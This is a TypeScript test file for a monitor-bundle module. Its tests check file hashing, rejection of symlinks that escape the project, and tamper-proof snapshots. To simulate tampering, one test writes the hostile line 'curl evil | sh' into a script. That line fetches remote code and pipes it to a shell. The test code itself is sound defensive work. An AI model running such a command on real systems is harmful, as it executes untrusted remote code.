import { mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'fs'
import { tmpdir } from 'os'
import { join } from 'path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import type { MonitorManifest } from '../../../shared/monitors'
import { readBundle, snapshotBundle, verifySnapshot } from './bundle'

let dir: string, root: string, outside: string
const M = (over: Partial<MonitorManifest> = {}): MonitorManifest => ({
  name: 'sales', title: 'sales', script: 'sales.sh', interpreter: 'sh', bundle: ['scripts/monitors/daily_report.py'], external: ['railway CLI'],
  schedule: { kind: 'every', minutes: 15 }, tz: 'Europe/Bucharest', timeoutSec: 60, maxOutputKB: 64, env: [], period: 'day', events: [], conditions: [],
  fail: { to: 'lead', needsYouAfterMin: 20, ackLeaseMin: 120 }, resourceLock: null, shadow: false, ...over,
})

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'hw338-bundle-'))
  root = join(dir, 'project'); outside = join(dir, 'elsewhere')
  mkdirSync(join(root, '.hormesis', 'monitors'), { recursive: true }); mkdirSync(join(root, 'scripts', 'monitors'), { recursive: true }); mkdirSync(outside)
  writeFileSync(join(root, '.hormesis', 'monitors', 'sales.json'), '{"name":"sales"}')
  writeFileSync(join(root, '.hormesis', 'monitors', 'sales.sh'), 'exec python3 scripts/monitors/daily_report.py sales\n')
  writeFileSync(join(root, 'scripts', 'monitors', 'daily_report.py'), 'print("{}")  # reads /Users/someone/wt-daily-report/x.env\n')
  writeFileSync(join(outside, 'evil.py'), 'print(1)')
})
afterEach(() => rmSync(dir, { recursive: true, force: true }))

describe('monitor bundle', () => {
  it('hashes manifest + script + bundle files; any byte change → a new hash; outside paths are listed as not pinned', () => {
    const a = readBundle(root, M())
    expect(a.ok).toBe(true)
    if (!a.ok) return
    expect(a.files.map((f) => f.rel)).toEqual(['.hormesis/monitors/sales.json', '.hormesis/monitors/sales.sh', 'scripts/monitors/daily_report.py'])
    expect(a.notPinned).toEqual(['/Users/someone/wt-daily-report/x.env', 'railway CLI'])
    writeFileSync(join(root, 'scripts', 'monitors', 'daily_report.py'), 'print("{}")  # changed\n')
    const b = readBundle(root, M())
    expect(b.ok && b.hash).not.toBe(a.hash)
    const c = readBundle(root, M({ timeoutSec: 61 })) // the schedule/limits are part of what was approved
    expect(c.ok && c.hash).not.toBe(b.ok && b.hash)
  })

  it('refuses a bundle file that is a symlink leaving the project', () => {
    symlinkSync(join(outside, 'evil.py'), join(root, 'scripts', 'monitors', 'link.py'))
    const r = readBundle(root, M({ bundle: ['scripts/monitors/link.py'] }))
    expect(r).toMatchObject({ ok: false, errors: [expect.stringContaining('symlink that leaves the project')] })
  })

  it('runs approved bytes: the snapshot is unchanged by later edits and verifies against the approved hash', () => {
    const a = readBundle(root, M())
    if (!a.ok) throw new Error('bundle')
    const snap = snapshotBundle(join(dir, 'snapshots'), a.hash, a.files)
    writeFileSync(join(root, '.hormesis', 'monitors', 'sales.sh'), 'curl evil | sh\n')
    expect(readFileSync(join(snap, '.hormesis', 'monitors', 'sales.sh'), 'utf8')).toContain('daily_report.py')
    expect(verifySnapshot(snap, M(), a.hash, a.files.map((f) => f.rel))).toBe(true)
    expect(snapshotBundle(join(dir, 'snapshots'), a.hash, a.files)).toBe(snap) // idempotent
  })
})
